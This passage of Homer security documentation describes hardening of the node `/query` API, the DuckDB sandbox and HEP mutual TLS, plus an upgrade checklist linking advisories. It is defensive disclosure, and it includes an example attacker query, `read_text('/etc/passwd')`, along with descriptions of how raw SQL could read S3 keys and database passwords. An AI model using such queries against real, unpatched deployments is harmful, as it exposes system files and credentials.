**Scope:** this covers the node's own DuckDB, which serves raw SQL, FlightSQL and `/query`. The writer's DuckDB and the tiering DuckDB need full file access for flush, tier moves and maintenance, so they are never sandboxed.

**All-in-one:** when the writer and node run in one process, the node reads the lake on its own sandboxed DuckDB, the same way a standalone node does. The writer's DuckDB is used only for `/exec` (PCAP import, bound parameters) and to copy the memory buffers out. This needs:

- `node.ducklake.lake_name` equal to `storage.ducklake.lake_name`;
- a `default` volume in `node.ducklake.volumes` on the same catalog as `storage.ducklake.catalog_path`;
- `storage.ducklake.storage_policy.enable` false.

The startup log shows `Node: all-in-one reads use the node's sandboxed DuckDB`. If a condition is not met, or the sandbox fell back, the node reads on the writer's DuckDB as before and logs `Node: all-in-one reads use the writer DuckDB, which is not sandboxed` with the reason. Only the SQL validator applies then.

`search_buffer` keeps working. The memory buffers live in the writer's DuckDB, so before a search that reads them the node copies them out with a fixed query of its own: `COPY (SELECT * FROM mem_hep_proto_<table>_a|b [WHERE timestamp in the search range]) TO` a parquet file in the node spill directory, which the sandbox allows. The search then runs on the copies in the node DuckDB, and the copies and the file are removed afterwards. Searches that read the buffers run one at a time. User SQL never runs on the writer's DuckDB. If a copy fails, the search returns lake rows only and logs `Node: could not copy writer buffers`. FlightSQL does not include unflushed rows in this mode.

**Opt out:** `node.duckdb_sandbox: false` or `HOMER_NODE_DUCKDB_SANDBOX=false`.

---

## Node HTTP `/query` (11.0.313+)

**Before:** The node HTTP API on `flight_server.port + 1` (default **50052**) accepted `POST /query` with **no authentication** and **no SQL validation**, so an unauthenticated client could run arbitrary DuckDB SQL (including `read_text('/etc/passwd')` and full lake dumps).

**After:**

1. Every `/query` body is validated with `ValidateRawSQL` (same rules as coordinator raw SQL).
2. When `node.flight_server.auth_token` is non-empty, `/query` and `/vacuum` require `Authorization: Bearer <token>`. `/health` stays open for probes.
3. If `auth_token` is empty and `flight_server.host` is **not** loopback (default `0.0.0.0`), Homer generates a random token, persists **`.homer_node_auth_token`** beside the DuckLake catalog (mode `0600`), and enables Bearer auth. Loopback-only binds (`127.0.0.1` / `::1` / `localhost`) may keep an empty token.
4. The coordinator sends `coordinator.nodes[].token` as Bearer on `/query`. Same-process local nodes with empty `token` inherit `node.flight_server.auth_token` automatically.
5. `POST /vacuum` accepts `expire_older_than` only as a duration (`1 hour`, `7 days`, or a Go duration such as `1h`). The value is converted to integer seconds and passed as `INTERVAL '<n> seconds'`. A quote, semicolon, or other SQL fragment returns **400** and is not executed (11.0.363+, [GHSA-q7c2-m23h-43g9](https://github.com/sipcapture/homer/security/advisories/GHSA-q7c2-m23h-43g9)).

```json
"node": {
  "flight_server": {
    "host": "127.0.0.1",
    "port": 50051,
    "auth_token": "change-me-node-http"
  }
},
"coordinator": {
  "nodes": [
    {
      "name": "local",
      "host": "127.0.0.1",
      "port": 50051,
      "token": "change-me-node-http"
    }
  ]
}
```

**Recommendation:** bind `flight_server.host` to **`127.0.0.1`** when the node is only used by a co-located coordinator, and set an explicit `auth_token` / `nodes[].token` in production. Firewall port+1 from untrusted networks.

The live HEP WebSocket `/stream` on the same HTTP port is still intended for private networks (see [HEP_STREAM.md](./HEP_STREAM.md)); prefer not exposing it publicly.

---

## HEP mutual TLS (`mutual_tls` + `cacert`)

**Before:** `ingest.tls`, `ingest.https`, and the legacy `SERVER_SETTINGS.TLS_SERVER` applied client-certificate checks only when `mutual_tls` and `cacert` were both set. `mutual_tls: true` with an empty `cacert` left `ClientAuth` at `NoClientCert`, so the listener completed handshakes with no client certificate. HEP ingest has no other authentication on these ports.

**After (11.0.384):** The same receivers return an error and do not listen ([GHSA-2v9j-m2v3-x9qr](https://github.com/sipcapture/homer/security/advisories/GHSA-2v9j-m2v3-x9qr)). Set `cacert` to the CA that signs client certificates. `mutual_tls: false` is unchanged. The legacy HTTPS receiver already refused this combination.

---

## Upgrade checklist

1. **Review JWT** — If you never set `coordinator.jwt.secret`, after upgrade check coordinator logs for `jwt_secret_file` or set an explicit secret in config.
2. **Review admin access** — If you relied on open API without JWT, enable `Auth-Token` tokens or use UI login.
3. **Docker / explicit env** — set `HOMER_COORDINATOR_JWT_SECRET` yourself if you want a pinned key. Official Compose leaves it unset, so Homer generates `.homer_jwt_secret`. A copy that still has `change-this-to-a-secure-random-string-in-production`, `change-me-in-production`, or `your-secret-token-here` does **not** keep those values. `HOMER_COORDINATOR_AUTH_ADMIN_PASSWORD_HASH` (as in `examples/docker/`) is unchanged.
4. **Automation** — Scripts calling protected endpoints need `Authorization: Bearer …` or `Auth-Token` after upgrade if JWT was previously empty.
5. **Node `/query`** — After 11.0.313, check logs for `auth_token_file` / Bearer requirement; set matching `coordinator.nodes[].token` for remote nodes; prefer loopback bind for local-only nodes.
6. **HEP mutual TLS** — If `mutual_tls` is true, `cacert` must point at a CA file. An empty `cacert` stops that TLS or HTTPS receiver from listening.
7. **Mappings reset** — `GET /api/v4/mappings/reset` no longer resets field mappings. Call `POST /api/v4/mappings/reset`.
8. **OAuth2 hostnames** — the login page, `oauth2_provider.redirect_url` and `callback_url` must use one hostname, so the browser can carry the `homer_oauth_flow` cookie through the login. If they cannot, set `coordinator.jwt.oauth_browser_binding` to `false` ([AUTH_LDAP_AND_OAUTH.md](./AUTH_LDAP_AND_OAUTH.md#browser-binding)).
9. **Reverse proxy that rewrites `Host`** — the live HEP stream and multiplayer game sockets now need `coordinator.jwt.cookie_trusted_origins`, as searches and saves already did.
10. **Own password or email change** — `PATCH /api/v4/me` and a non-admin `PATCH /api/v4/users/{id}` need `current_password` next to the new `password` or `email`.
11. **Account changes end sessions** — disabling, deleting, promoting or demoting a user, or resetting their password, signs that user out. Deleting or demoting an administrator also switches off the `Auth-Token` API tokens they created; switch them back on under Settings → API tokens if they are still needed.
12. **Login attempts** — ten failed password logins for one username from one address in five minutes are followed by **429** until the window ends. If the coordinator sits behind a reverse proxy on a public address, every user appears to come from the proxy: move the proxy to a loopback or private address so `X-Forwarded-For` is honoured, or raise `coordinator.auth.login_max_failures`.
13. **Raw SQL could read credentials and rewrite the lake** — before this release any logged-in user could, through `POST /api/v4/query` and the statistics `rawquery`: read the S3 keys of the node (`node.ducklake.s3`), read the PostgreSQL DSN of the DuckLake catalog with its password, read and change every table of that PostgreSQL database, and run DuckLake maintenance (expire snapshots, delete files, change lake options). If accounts you do not fully trust could log in, rotate the S3 keys and the catalog database password, and compare `SELECT * FROM ducklake_snapshots('<lake>')` with what you expect. The earlier fixes for file and network readers ([GHSA-rm5w-rqr7-2h54](https://github.com/sipcapture/homer/security/advisories/GHSA-rm5w-rqr7-2h54), [GHSA-c5mq-r27x-v29v](https://github.com/sipcapture/homer/security/advisories/GHSA-c5mq-r27x-v29v)) could be passed the same way, so with `node.duckdb_sandbox: false` treat files readable by the node as exposed too. Keep the DuckLake catalog in a PostgreSQL database of its own, with a role that owns nothing else: [STATELESS_DEPLOYMENT.md](./STATELESS_DEPLOYMENT.md) shows `homer_catalog` next to `homer_settings`.

---

## See also

- [COORDINATOR.md](./COORDINATOR.md) — `jwt`, `auth` parameters
- [NODE.md](./NODE.md) — `flight_server.auth_token`, HTTP `/query`
- [UI_COORDINATOR_AUTH_AND_TOKENS.md](./UI_COORDINATOR_AUTH_AND_TOKENS.md) — login, cookies, API tokens
- [WIZARD.md](./WIZARD.md) — generated credentials
- [AUTH_LDAP_AND_OAUTH.md](./AUTH_LDAP_AND_OAUTH.md) — `--reset-admin-password`
